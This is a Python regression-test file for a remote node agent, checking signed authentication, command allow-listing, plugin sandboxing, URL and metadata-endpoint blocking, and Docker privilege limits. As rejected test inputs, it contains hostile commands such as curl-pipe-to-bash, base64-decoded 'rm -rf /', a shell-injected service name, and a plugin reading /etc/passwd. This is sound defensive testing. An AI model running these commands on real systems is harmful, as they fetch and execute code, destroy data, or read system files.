import asyncio
import os
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import AsyncMock, Mock, patch

import aiohttp

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from utils.auth import authenticate
from utils.dockerManager import DockerManager
from utils.executeUtils import executeUtils
from utils.logger import MAX_LOG_FILE_BYTES, _log_rotation
from utils.plugin_manager import NodePluginBase, _RegisteredPluginAction, _plugin_import_allowed, node_plugin_manager
from utils.shellTaskUtils import shellTaskUtils
from utils.security import (
    SecurityError,
    build_command_argv,
    command_is_allowed,
    validate_http_url,
    validate_loopback_tcp_target,
)
from utils.signUtil import needs_signature
from node_agent.gen.tenon_proto.tenon.node.v1 import command_pb2, node_control_pb2
from node_agent.protocol.signing import generate_grpc_signature, generate_signature
from node_agent.rpc.bootstrap import build_grpclib_mapping, get_registered_methods
from node_agent.rpc.client_tunnel import NodeGrpcTunnelClient
from node_agent.rpc.context import GrpcOutboundBridge, RpcNodeContext
from node_agent.rpc.handlers.lifecycle import _validate_upgrade_request
from node_agent.services.command import CommandService
from node_agent.services.docker import DockerService
from node_agent.services.remote_desktop import RemoteDesktopService
from node_agent.services.terminal import TerminalService
from node_agent.transport.connection_config import NodeConnectionConfig


class _FakeResponse:
    status = 200

    def __init__(self, recorder):
        self.recorder = recorder

    async def __aenter__(self):
        return self

    async def __aexit__(self, exc_type, exc, tb):
        return False

    async def json(self):
        return {
            "status": 1,
            "data": {
                "access": "access-token",
                "refresh": "refresh-token",
                "server_name": "test",
            },
        }

    async def text(self):
        return "{}"


class _FakeSession:
    def __init__(self):
        self.payload = None

    def post(self, path, json=None, timeout=None):
        self.payload = json
        return _FakeResponse(self)


class _FakeWebSocket:
    def __init__(self):
        self.messages = []

    async def websocket_send_json(self, data):
        self.messages.append(data)


class AuthRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def test_authenticate_never_sends_plaintext_node_token(self):
        session = _FakeSession()

        _session, ok, access, refresh = await authenticate(
            session,
            "http://server/api/auth/nodeAuth",
            {"node_name": "node-a", "signing_token": "node-secret"},
        )

        self.assertTrue(ok)
        self.assertEqual(access, "access-token")
        self.assertEqual(refresh, "refresh-token")
        self.assertNotIn("node_token", session.payload)
        self.assertNotIn("signing_token", session.payload)
        self.assertIn("timestamp", session.payload)
        self.assertIn("signature", session.payload)


class SigningRegressionTests(unittest.TestCase):
    def test_plugin_uninstall_actions_are_critical(self):
        self.assertTrue(needs_signature("plugin:uninstall"))
        self.assertTrue(needs_signature("plugin:uninstall:result"))


class DockerBuildRegressionTests(unittest.TestCase):
    def test_docker_build_rejects_local_context_and_path_escape(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {"docker_manager": True, "docker_image_manage": True})
        with self.assertRaises(SecurityError):
            service._build_image({
                "context_url": "file:///tmp/context.tar",
                "image": "registry.example.local/sample/pytorch:latest",
            })
        with self.assertRaises(SecurityError):
            service._build_image({
                "context_url": "https://93.184.216.34/context.tar.gz",
                "dockerfile": "../Dockerfile",
                "image": "registry.example.local/sample/pytorch:latest",
            })

    def test_docker_build_result_does_not_echo_registry_login(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {
            "docker_manager": True,
            "docker_image_manage": True,
            "docker_allowed_registries": "registry.example.local",
        })
        calls = []

        def fake_run(command, timeout, label):
            calls.append((command, label))
            if label == "docker push":
                return {"stdout": "registry.example.local/sample/pytorch@sha256:" + ("a" * 64), "stderr": ""}
            return {"stdout": "", "stderr": ""}

        with (
            patch.object(service, "_run_docker_command", side_effect=fake_run),
            patch.object(service, "_docker_login") as docker_login,
        ):
            result = service._build_image({
                "context_url": "https://93.184.216.34/context.tar.gz",
                "dockerfile": "Dockerfile",
                "image": "registry.example.local/sample/pytorch:latest",
                "push": True,
                "registry_login": {
                    "server": "registry.example.local",
                    "username": "build_user",
                    "password": "secret-password",
                },
            })

        docker_login.assert_called_once()
        self.assertNotIn("registry_login", result)
        self.assertNotIn("secret-password", str(result))
        self.assertTrue(result["pushed"])


class ConfigRegressionTests(unittest.TestCase):
    @staticmethod
    def _config_samples() -> dict[str, str]:
        """返回所有可校验的配置文本：已提交的默认模板 + 本地部署配置（若存在）。"""
        from node_agent.cli.commands.config import _DEFAULT_CONFIG_TEMPLATE

        samples = {'_DEFAULT_CONFIG_TEMPLATE': _DEFAULT_CONFIG_TEMPLATE}
        local_config = ROOT / "config.toml"
        if local_config.is_file():
            samples['config.toml'] = local_config.read_text(encoding="utf-8")
        return samples

    def test_sample_config_uses_safe_defaults(self):
        samples = self._config_samples()
        self.assertIn('_DEFAULT_CONFIG_TEMPLATE', samples)
        for sample_name, config_text in samples.items():
            with self.subTest(sample=sample_name):
                self.assertIn('enable_SSL = true', config_text)
                self.assertIn('client_token = ""', config_text)
                for flag in (
                    "execute_command",
                    "connect_terminal",
                    "download_file",
                    "load_plugins",
                    "file_manager",
                    "file_manager_write",
                    "file_manager_delete",
                    "file_manager_chmod",
                    "file_manager_upload",
                    "allow_file_manager_host_path",
                    "docker_manager",
                    "docker_image_manage",
                    "docker_container_manage",
                    "docker_network_manage",
                    "docker_volume_manage",
                    "docker_config_manage",
                ):
                    self.assertIn(f"{flag} = false", config_text)
                self.assertIn('trusted_download_hosts = ""', config_text)
                self.assertNotIn("allow_managed_workspace_private_urls", config_text)
                self.assertNotIn("allow_plugin_private_urls", config_text)
                self.assertNotIn("allow_docker_private_build_context_urls", config_text)

    def test_node_websocket_auth_uses_header_not_url_token(self):
        conn = NodeConnectionConfig(
            ws_base_url="wss://panel.example/ws/node/node_client",
            http_base_url="https://panel.example",
            download_file_url="https://panel.example/api/files/node/download",
            auth_path="https://panel.example/api/auth/nodeAuth",
            auth_data={"node_name": "node-a"},
        )

        self.assertEqual(conn.ws_url(), "wss://panel.example/ws/node/node_client")
        self.assertEqual(conn.ws_headers("access-token"), {
            "Authorization": "Bearer access-token",
            "Origin": "https://panel.example",
        })
        self.assertNotIn("access-token", conn.ws_url())


class NodeUpgradeRegressionTests(unittest.TestCase):
    def test_node_upgrade_rejects_service_name_shell_injection(self):
        req = node_control_pb2.TriggerAgentUpgradeRequest(
            request_id="upgrade-1",
            version="1.2.3",
            install_dir="/opt/node-client",
            venv_dir="/opt/node-client/venv",
            service_name="node-client;touch /tmp/pwned",
            source_url="https://93.184.216.34/source.tar.gz",
            source_sha256="a" * 64,
            requirements_url="https://93.184.216.34/requirements.txt",
            requirements_sha256="b" * 64,
        )

        with self.assertRaises(ValueError):
            _validate_upgrade_request(req, config_getter=None)

    def test_node_upgrade_accepts_safe_systemd_instance_service_name(self):
        req = node_control_pb2.TriggerAgentUpgradeRequest(
            request_id="upgrade-1",
            version="1.2.3",
            install_dir="/opt/node-client",
            venv_dir="/opt/node-client/venv",
            service_name="node-client@worker-1",
            source_url="https://93.184.216.34/source.tar.gz",
            source_sha256="a" * 64,
            requirements_url="https://93.184.216.34/requirements.txt",
            requirements_sha256="b" * 64,
        )
        parsed = _validate_upgrade_request(req, config_getter=None)

        self.assertEqual(parsed["service_name"], "node-client@worker-1")

    def test_node_upgrade_private_artifact_requires_trusted_download_host(self):
        req = node_control_pb2.TriggerAgentUpgradeRequest(
            request_id="upgrade-1",
            version="1.2.3",
            source_url="https://10.20.30.40/source.tar.gz",
            source_sha256="a" * 64,
            requirements_url="https://10.20.30.40/requirements.txt",
            requirements_sha256="b" * 64,
        )
        with self.assertRaises(SecurityError):
            _validate_upgrade_request(req, config_getter=lambda: {"safe": {"trusted_download_hosts": ""}})

        parsed = _validate_upgrade_request(
            req,
            config_getter=lambda: {"safe": {"trusted_download_hosts": "10.20.30.40"}},
        )
        self.assertEqual(parsed["source_url"], req.source_url)


class ExecuteRegressionTests(unittest.IsolatedAsyncioTestCase):
    def test_command_policy_rejects_shell_expansion_and_pipe_bypass(self):
        self.assertFalse(command_is_allowed("cmd=rm; ${cmd} -rf /")[0])
        self.assertFalse(command_is_allowed("echo hello && whoami")[0])
        self.assertFalse(command_is_allowed("echo hello; whoami")[0])
        self.assertFalse(command_is_allowed("echo hello > /tmp/out")[0])
        self.assertFalse(command_is_allowed("echo cm0gLXJmIC8= | base64 -d | sh")[0])
        self.assertFalse(command_is_allowed("echo rm -rf / | sh")[0])
        self.assertFalse(command_is_allowed("bash -c 'id'")[0])
        self.assertFalse(command_is_allowed("python3 -c 'import os; os.system(\"id\")'")[0])
        self.assertFalse(command_is_allowed("curl http://example.invalid/a.sh | bash")[0])

    def test_command_policy_honors_server_disabled_patterns(self):
        self.assertFalse(command_is_allowed("echo hello && rm -rf /", "rm\\s+-rf")[0])
        self.assertTrue(command_is_allowed("echo hello", "rm\\s+-rf")[0])

    def test_node_commands_use_direct_argv_without_shell_interpreter(self):
        self.assertEqual(build_command_argv("echo hello"), ["echo", "hello"])
        with self.assertRaises(SecurityError):
            build_command_argv("echo hello && whoami")

    async def test_legacy_execute_uses_direct_argv_without_shell_interpreter(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                fake_process = Mock()
                fake_process.poll.return_value = 0
                fake_process.stdout = Mock()
                fake_process.stderr = Mock()
                fake_thread = Mock()
                with (
                    patch("utils.executeUtils.subprocess.Popen", return_value=fake_process) as popen,
                    patch("utils.executeUtils.Thread", return_value=fake_thread),
                    patch("utils.executeUtils.logger"),
                ):
                    service = executeUtils(ws)
                    service.executeShellCommand(
                        "33333333-3333-3333-3333-333333333333",
                        None,
                        "echo hello",
                    )
                    service.close()

                args, kwargs = popen.call_args
                self.assertEqual(args[0], ["echo", "hello"])
                self.assertIs(kwargs["shell"], False)
                self.assertNotIn("-c", args[0])
            finally:
                os.chdir(old_cwd)

    async def test_scheduled_task_uses_direct_argv_without_shell_interpreter(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                fake_process = Mock()
                fake_process.poll.return_value = 0
                fake_process.stdout = Mock()
                fake_process.stderr = Mock()
                fake_thread = Mock()
                fake_task = Mock(max_count=0, count=0)
                with (
                    patch("utils.shellTaskUtils.subprocess.Popen", return_value=fake_process) as popen,
                    patch("utils.shellTaskUtils.Thread", return_value=fake_thread),
                    patch("utils.shellTaskUtils.logger"),
                ):
                    service = shellTaskUtils(ws)
                    service._shellTaskUtils__record_path = str(Path(tmpdir) / "record")
                    service._shellTaskUtils__get_task = Mock(return_value=fake_task)
                    service._shellTaskUtils__run_shell(
                        "echo hello",
                        "44444444-4444-4444-4444-444444444444",
                        None,
                    )
                    service.close()

                args, kwargs = popen.call_args
                self.assertEqual(args[0], ["echo", "hello"])
                self.assertIs(kwargs["shell"], False)
                self.assertNotIn("-c", args[0])
            finally:
                os.chdir(old_cwd)

    async def test_scheduled_task_rejects_shell_control_operators_before_schedule(self):
        ws = _FakeWebSocket()
        with patch("utils.shellTaskUtils.logger"):
            service = shellTaskUtils(ws, command_policy={"strict": False})
            with patch.object(service._shellTaskUtils__scheduler, "add_job") as add_job:
                result = service.add_task({
                    "uuid": "66666666-6666-6666-6666-666666666666",
                    "name": "blocked command",
                    "type": "interval",
                    "shell": "echo hello && whoami",
                    "time": 5,
                    "exec_count": 1,
                })

        self.assertFalse(result)
        add_job.assert_not_called()

    async def test_command_service_rejects_shell_interpreter_without_spawning_shell(self):
        service = CommandService()
        with patch("asyncio.create_subprocess_shell", new=AsyncMock()) as shell_mock:
            result = await service.execute({"command": "bash -c 'id'"})
        self.assertFalse(result["success"])
        shell_mock.assert_not_called()

    async def test_rejected_command_sends_stop_event_without_process(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with patch("utils.executeUtils.logger"):
                    service = executeUtils(ws)
                    service.executeShellCommand(
                        "22222222-2222-2222-2222-222222222222",
                        None,
                        "echo rm -rf / | sh",
                    )
                    deadline = time.time() + 2
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)
                    service.close()
                stops = [message for message in ws.messages if message["action"] == "execute:stop"]
                self.assertEqual(len(stops), 1)
                self.assertEqual(stops[0]["data"]["code"], -126)
            finally:
                os.chdir(old_cwd)

    async def test_non_strict_policy_still_rejects_shell_control_operators(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with (
                    patch("utils.executeUtils.subprocess.Popen") as popen,
                    patch("utils.executeUtils.logger"),
                ):
                    service = executeUtils(ws, command_policy={"strict": False})
                    service.executeShellCommand(
                        "55555555-5555-5555-5555-555555555555",
                        None,
                        "echo hello && whoami",
                    )
                    deadline = time.time() + 2
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)
                    service.close()
                popen.assert_not_called()
                stops = [message for message in ws.messages if message["action"] == "execute:stop"]
                self.assertEqual(len(stops), 1)
                self.assertEqual(stops[0]["data"]["code"], -126)
            finally:
                os.chdir(old_cwd)

    async def test_large_stderr_does_not_block_stop_event(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with patch("utils.executeUtils.logger"):
                    service = executeUtils(ws)
                    command = (
                        f"{sys.executable} -c \"import sys;"
                        "sys.stderr.write('x'*200000);"
                        "sys.stderr.flush()\""
                    )

                    service.executeShellCommand("11111111-1111-1111-1111-111111111111", None, command)
                    deadline = time.time() + 8
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)

                    service.close()
                self.assertTrue(any(message["action"] == "execute:stop" for message in ws.messages))
            finally:
                os.chdir(old_cwd)


class _ImportEscapePlugin(NodePluginBase):
    plugin_id = "sandbox-test"
    permissions = []

    async def handle_escape(self, payload):
        del payload
        import subprocess  # noqa: F401
        return True


class _OpenEscapePlugin(NodePluginBase):
    plugin_id = "sandbox-open-test"
    permissions = []

    async def handle_escape(self, payload):
        del payload
        with open("/etc/passwd", "r", encoding="utf-8"):
            return True


class PluginSandboxRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        node_plugin_manager._plugins.clear()
        node_plugin_manager._action_map.clear()
        node_plugin_manager._manifests.clear()

    async def asyncTearDown(self):
        node_plugin_manager._plugins.clear()
        node_plugin_manager._action_map.clear()
        node_plugin_manager._manifests.clear()

    async def test_runtime_import_escape_is_blocked(self):
        plugin = _ImportEscapePlugin()
        node_plugin_manager._plugins[plugin.plugin_id] = plugin
        node_plugin_manager._action_map["plugin:sandbox-test:escape"] = _RegisteredPluginAction(
            plugin,
            plugin.handle_escape,
            30,
        )

        ok = await node_plugin_manager.handle_action("plugin:sandbox-test:escape", {})

        self.assertFalse(ok)

    def test_import_allowlist_covers_command_line_splitting(self):
        """命令行拆分属于插件必需的中性能力，宿主必须提供。"""
        self.assertTrue(_plugin_import_allowed("shlex"))
        self.assertTrue(_plugin_import_allowed("shlex.split"))

    def test_import_allowlist_still_rejects_process_and_network_roots(self):
        """扩充白名单不得连带放行进程、网络与动态执行模块。"""
        for name in (
            "subprocess",
            "socket",
            "os",
            "sys",
            "importlib",
            "ctypes",
            "multiprocessing",
            "http.server",
        ):
            self.assertFalse(_plugin_import_allowed(name), name)

    async def test_runtime_open_escape_is_blocked(self):
        plugin = _OpenEscapePlugin()
        node_plugin_manager._plugins[plugin.plugin_id] = plugin
        node_plugin_manager._action_map["plugin:sandbox-open-test:escape"] = _RegisteredPluginAction(
            plugin,
            plugin.handle_escape,
            30,
        )

        ok = await node_plugin_manager.handle_action("plugin:sandbox-open-test:escape", {})

        self.assertFalse(ok)


class NetworkBoundaryRegressionTests(unittest.IsolatedAsyncioTestCase):
    def test_download_url_rejects_metadata_and_loopback_targets(self):
        with self.assertRaises(SecurityError):
            validate_http_url("http://169.254.169.254/latest/meta-data", "download_url")
        with self.assertRaises(SecurityError):
            validate_http_url("http://127.0.0.1:9000/object", "download_url")

    def test_remote_desktop_target_must_be_loopback(self):
        self.assertEqual(validate_loopback_tcp_target("127.0.0.1", 3389), ("127.0.0.1", 3389))
        with self.assertRaises(SecurityError):
            validate_loopback_tcp_target("192.168.1.10", 3389)

    def test_terminal_ssh_target_must_be_loopback(self):
        if os.name == "nt":
            self.skipTest("Windows 终端使用本地 WinPTY，不经过 Paramiko SSH 路径")
        service = TerminalService()
        with patch("paramiko.SSHClient") as ssh_client:
            self.assertFalse(service._ssh_connect("192.168.1.10", 22, "root", "secret", False))
        ssh_client.assert_not_called()

    async def test_remote_desktop_requires_verify_url(self):
        ws = _FakeWebSocket()
        service = RemoteDesktopService(ws, session=None)
        await service.prepare({
            "session_id": "rdp-1",
            "token": "ticket",
            "node_relay_url": "ws://192.0.2.1/relay",
            "target_host": "127.0.0.1",
            "target_port": 3389,
        })
        self.assertEqual(ws.messages[-1]["action"], "remote_desktop:error")
        self.assertIn("verify_url", ws.messages[-1]["data"]["msg"])

    def test_remote_desktop_verify_and_relay_must_match_configured_origin(self):
        ws = _FakeWebSocket()
        ws._connection = NodeConnectionConfig(
            ws_base_url="ws://93.184.216.34:8080/ws/node/node_client",
            http_base_url="http://93.184.216.34:8080",
            download_file_url="http://93.184.216.34:8080/api/files/node/download",
            auth_path="http://93.184.216.34:8080/api/auth/nodeAuth",
            auth_data={},
        )
        ws.safe_enabled = lambda _key, default=False: default
        service = RemoteDesktopService(ws, session=None)

        self.assertEqual(
            service._validate_trusted_verify_url("http://93.184.216.34:8080/api/remote/verify"),
            "http://93.184.216.34:8080/api/remote/verify",
        )
        self.assertEqual(
            service._validate_trusted_relay_url("ws://93.184.216.34:8080/ws/remote/relay"),
            "ws://93.184.216.34:8080/ws/remote/relay",
        )
        with self.assertRaises(SecurityError):
            service._validate_trusted_verify_url("http://93.184.216.35:8080/api/remote/verify")
        with self.assertRaises(SecurityError):
            service._validate_trusted_relay_url("ws://93.184.216.35:8080/ws/remote/relay")


class DockerBoundaryRegressionTests(unittest.TestCase):
    def test_managed_workload_container_payload_is_not_silently_dropped(self):
        payload = {
            "image": "ubuntu:latest",
            "name": "sm-workload-job-1",
            "env": [{"key": "SM_WORKLOAD_ID", "value": "job-1"}],
            "mounts": [{
                "source": "/var/lib/tenon/workloads/job-1/checkpoints",
                "target": "/workspace/checkpoints",
                "type": "bind",
                "mode": "rw",
            }],
            "memory": 1024 * 1024 * 1024,
            "cpu_limit": 1.5,
            "gpus": "device=0,2",
            "user": "nobody",
            "cap_drop": ["ALL"],
            "security_opt": ["no-new-privileges:true"],
        }
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})

        kwargs = service._container_create_kwargs(payload)

        self.assertEqual(kwargs["environment"]["SM_WORKLOAD_ID"], "job-1")
        self.assertEqual(
            kwargs["volumes"]["/var/lib/tenon/workloads/job-1/checkpoints"]["bind"],
            "/workspace/checkpoints",
        )
        self.assertEqual(kwargs["mem_limit"], 1024 * 1024 * 1024)
        self.assertEqual(kwargs["nano_cpus"], 1_500_000_000)
        self.assertEqual(kwargs["user"], "nobody")
        self.assertEqual(kwargs["cap_drop"], ["ALL"])
        self.assertEqual(kwargs["security_opt"], ["no-new-privileges:true"])
        request = kwargs["device_requests"][0]
        device_ids = request.get("DeviceIDs") if isinstance(request, dict) else getattr(request, "device_ids", None)
        self.assertEqual(device_ids, ["0", "2"])
        with self.assertRaises(SecurityError):
            service._validate_container_safety(kwargs)

        allowed_service = DockerService(
            _FakeWebSocket(),
            safe_config_getter=lambda: {"allow_docker_host_mounts": True},
        )
        allowed_service._validate_container_safety(kwargs)

    def test_legacy_docker_manager_accepts_managed_workload_payload(self):
        payload = {
            "image": "ubuntu:latest",
            "env": [{"key": "SM_WORKLOAD_ID", "value": "job-1"}],
            "mounts": [{
                "source": "/var/lib/tenon/workloads/job-1/checkpoints",
                "target": "/workspace/checkpoints",
                "type": "bind",
            }],
            "memory": 512 * 1024 * 1024,
            "cpu_limit": 2,
            "gpus": "device=1",
            "user": "nobody",
            "cap_drop": ["ALL"],
            "security_opt": ["no-new-privileges:true"],
        }
        manager = DockerManager(_FakeWebSocket(), safe_config_getter=lambda: {})

        kwargs = manager._DockerManager__container_create_kwargs(payload)

        self.assertEqual(kwargs["environment"]["SM_WORKLOAD_ID"], "job-1")
        self.assertEqual(kwargs["mem_limit"], 512 * 1024 * 1024)
        self.assertEqual(kwargs["nano_cpus"], 2_000_000_000)
        self.assertEqual(kwargs["volumes"]["/var/lib/tenon/workloads/job-1/checkpoints"]["bind"], "/workspace/checkpoints")
        self.assertEqual(kwargs["cap_drop"], ["ALL"])

    def test_docker_privileged_and_host_mounts_are_blocked_by_default(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"privileged": True})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"volumes": {"/": {"bind": "/host", "mode": "rw"}}})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"network": "host"})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"pid": "host"})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"security_opt": ["seccomp=unconfined"]})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"cap_add": ["SYS_ADMIN"]})

    def test_docker_local_volume_driver_opts_are_treated_as_host_mounts(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_compose_safety({
                "services": {"app": {"image": "ubuntu:latest", "volumes": ["hostvol:/host"]}},
                "volumes": {"hostvol": {"driver": "local", "driver_opts": {"type": "none", "o": "bind", "device": "/"}}},
            })

        allowed_service = DockerService(
            _FakeWebSocket(),
            safe_config_getter=lambda: {"allow_docker_host_mounts": True},
        )
        with self.assertRaises(SecurityError):
            allowed_service._validate_compose_safety({
                "services": {"app": {"image": "ubuntu:latest", "volumes": ["hostvol:/host"]}},
                "volumes": {"hostvol": {"driver": "local", "driver_opts": {"type": "none", "o": "bind", "device": "/"}}},
            })

    def test_docker_registry_defaults_to_allowlisted_registries(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        service._validate_image_registry("ubuntu:latest")
        with self.assertRaises(SecurityError):
            service._validate_image_registry("quay.io/org/image:latest")

    def test_docker_build_rejects_local_context_and_unsafe_dockerfile(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("file:///tmp/context.tar")
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("http://127.0.0.1/context.tar")
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("http://169.254.169.254/latest/meta-data")
        with self.assertRaises(SecurityError):
            service._validate_dockerfile_path("../Dockerfile")
        with self.assertRaises(SecurityError):
            service._validate_dockerfile_path("/etc/passwd")
        self.assertEqual(service._validate_build_context_url("https://93.184.216.34/context.tar.gz"), "https://93.184.216.34/context.tar.gz")
        self.assertEqual(service._validate_dockerfile_path("docker/Dockerfile"), "docker/Dockerfile")


class StabilityRegressionTests(unittest.TestCase):
    def test_file_logger_rotates_before_size_limit_is_exceeded(self):
        class _Message:
            def __len__(self):
                return 2

        class _File:
            def tell(self):
                return MAX_LOG_FILE_BYTES - 1

        self.assertTrue(_log_rotation(_Message(), _File()))

    def test_tunnel_reconnect_uses_exponential_backoff(self):
        client = NodeGrpcTunnelClient(session=None, config_getter=lambda: {"server": {"client_name": "n1"}})
        attempts = 0
        sleeps = []

        async def _fail_once():
            nonlocal attempts
            attempts += 1
            if attempts >= 4:
                client._closing = True
                return
            raise RuntimeError("transient tunnel error")

        async def _fake_sleep(delay):
            sleeps.append(delay)

        client.run_once = _fail_once
        with patch("node_agent.rpc.client_tunnel.asyncio.sleep", side_effect=_fake_sleep):
            asyncio.run(client.run_forever())

        self.assertEqual(sleeps, [2, 4, 8])


class TunnelStabilityRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def test_handler_exception_maps_to_internal_grpc_error(self):
        from grpclib.const import Cardinality, Status
        from grpclib.exceptions import GRPCError
        from node_agent.gen.tenon_proto.tenon.common.v1.common_pb2 import Ack
        from node_agent.rpc.interceptors import wrap_endpoint_with_interceptors
        from node_agent.rpc.registry import RpcEndpointSpec

        async def _boom(_stream):
            raise RuntimeError("boom")

        spec = RpcEndpointSpec(
            full_method="/tenon.node.v1.Test/Boom",
            cardinality=Cardinality.UNARY_UNARY,
            request_type=command_pb2.AbortShellRequest,
            response_type=Ack,
            handler=_boom,
            critical=False,
        )
        ctx = RpcNodeContext(
            config_getter=lambda: {},
            token_getter=lambda: "tok",
            outbound=GrpcOutboundBridge(lambda: "n1"),
        )
        wrapped = wrap_endpoint_with_interceptors(spec, lambda: ctx)

        class _Stream:
            metadata = {}
            peer = None
            deadline = None
            user_agent = None

            async def recv_message(self):
                return command_pb2.AbortShellRequest()

        with self.assertRaises(GRPCError) as exc_ctx:
            await wrapped(_Stream())
        self.assertEqual(exc_ctx.exception.status, Status.INTERNAL)

    async def test_abort_shell_rpc_dispatches_to_abort_command(self):
        task_uuid = "123e4567-e89b-12d3-a456-426614174000"
        token = "test-node-token"
        method = "/tenon.node.v1.CommandExecutionService/AbortShell"

        class _ShellExecute:
            def __init__(self):
                self.aborted = []

            def abort_command(self, value):
                self.aborted.append(value)

        class _Services:
            def __init__(self):
                self.shell_execute = _ShellExecute()
                self.exec_shell_single = None

        services = _Services()
        ctx = RpcNodeContext(
            config_getter=lambda: {"safe": {"execute_command": True}},
            token_getter=lambda: token,
            outbound=GrpcOutboundBridge(lambda: "n1"),
            services=services,
        )
        handler = build_grpclib_mapping(lambda: ctx)[method].func
        req = command_pb2.AbortShellRequest(task_uuid=task_uuid)
        meta = generate_grpc_signature(token, method, req.SerializeToString(deterministic=True))

        class _Stream:
            def __init__(self):
                self.metadata = meta
                self.peer = None
                self.deadline = None
                self.user_agent = None
                self.responses = []

            async def recv_message(self):
                return req

            async def send_message(self, message, *, end=False):
                self.responses.append(message)

        stream = _Stream()
        await handler(stream)
        self.assertTrue(stream.responses[0].ok)
        self.assertEqual(services.shell_execute.aborted, [task_uuid])


if __name__ == "__main__":
    unittest.main()
